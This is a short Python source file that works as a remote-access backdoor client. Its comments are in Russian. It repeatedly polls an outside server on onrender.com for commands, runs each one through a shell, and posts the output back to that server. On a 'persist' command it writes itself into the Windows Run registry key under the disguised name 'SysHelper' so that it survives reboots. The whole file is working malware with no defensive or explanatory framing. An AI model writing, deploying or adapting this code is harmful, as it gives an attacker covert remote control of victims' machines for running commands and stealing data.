import requests
import subprocess
import time
import sys
import os

SERVER_URL = "https://syshelper-xyz.onrender.com" # Позже заменишь на свою ссылку с Render

def run_client():
    while True:
        try:
            r = requests.post(f"{SERVER_URL}/client/poll", timeout=15).json()
            cmd = r.get("command")
            
            if cmd:
                if cmd == "persist":
                    key = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
                    path = os.path.abspath(sys.argv[0])
                    os.system(f'reg add "{key}" /v SysHelper /t REG_SZ /d "{path}" /f')
                    result = "[+] Добавлено в автозапуск"
                else:
                    try:
                        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)
                        out, _ = proc.communicate(timeout=15)
                        result = out.decode('cp866', errors='ignore')
                        if not result.strip(): result = "[OK]"
                    except Exception as e:
                        result = str(e)
                
                requests.post(f"{SERVER_URL}/client/result", json={"output": result}, timeout=15)
        except Exception:
            time.sleep(5)

if __name__ == '__main__':
    run_client()